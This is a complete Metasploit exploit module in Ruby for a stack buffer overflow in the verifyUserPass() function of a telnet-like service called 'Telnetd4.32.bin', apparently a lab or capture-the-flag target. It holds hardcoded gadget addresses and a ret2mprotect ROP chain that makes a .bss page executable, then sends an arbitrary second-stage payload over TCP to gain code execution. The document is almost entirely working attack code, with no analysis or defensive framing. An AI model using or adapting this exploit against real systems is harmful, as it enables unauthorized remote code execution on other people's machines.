class MetasploitModule < Msf::Exploit::Remote
  Rank = NormalRanking

  include Msf::Exploit::Remote::Tcp

  def initialize(info = {})
    super(update_info(info,
      'Name'           => 'Telnetd4.32.bin verifyUserPass Buffer Overflow (ret2mprotect)',
      'Description'    => %q{
        Stack buffer overflow in verifyUserPass() (gets, no canary, offset 372).
        NX bypass via ret2libc: mprotect(.bss, RWX) + read_nocancel(0, .bss, len)
        + jump to shellcode. Compatible with arbitrary Metasploit payloads.
      },
      'Author'         => ['SSI18'],
      'License'        => MSF_LICENSE,
      'Platform'       => 'linux',
      'Arch'           => ARCH_X86,
      'Targets'        => [
        ['Linux x86 (static, ret2mprotect)', {
          'Offset'     => 372,
          'Mprotect'   => 0x08073150,   # __mprotect
          'ReadNoCanc' => 0x080726b0,   # __read_nocancel
          'BssPage'    => 0x0810f000,   # page inside .bss (0x0810ef20..0x081145c8)
          'PageLen'    => 0x1000,
        }]
      ],
      'Payload'        => {
        'Space'    => 0x1000 - 1,
        'BadChars' => "\x0a",   # gets() truncates on newline; \x00 is OK
      },
      'DefaultTarget'  => 0,
      'DisclosureDate' => '2026-12-13'
    ))

    register_options([Opt::RPORT(4218)])
  end

  def exploit
    connect

    payload_len = payload.encoded.length
    if payload_len > target['PageLen']
      fail_with(Failure::BadConfig, "Payload too large (#{payload_len} > #{target['PageLen']})")
    end

    rop = ''
    rop << [target['Mprotect']].pack('V')
    rop << [target['ReadNoCanc']].pack('V')
    rop << [target['BssPage']].pack('V')
    rop << [target['PageLen']].pack('V')
    rop << [7].pack('V')

    rop << [target['ReadNoCanc']].pack('V')
    rop << [target['BssPage']].pack('V')
    rop << [0].pack('V')
    rop << [target['BssPage']].pack('V')
    rop << [payload_len].pack('V')

    stage1 = 'A' * target['Offset'] + rop + "\n"
    print_status("Sending stage 1 (#{stage1.length} bytes: padding + ROP + newline)")
    sock.put(stage1)

    print_status("Sending stage 2 (#{payload_len} bytes: payload)")
    sock.put(payload.encoded)

    handler
    disconnect
  end
end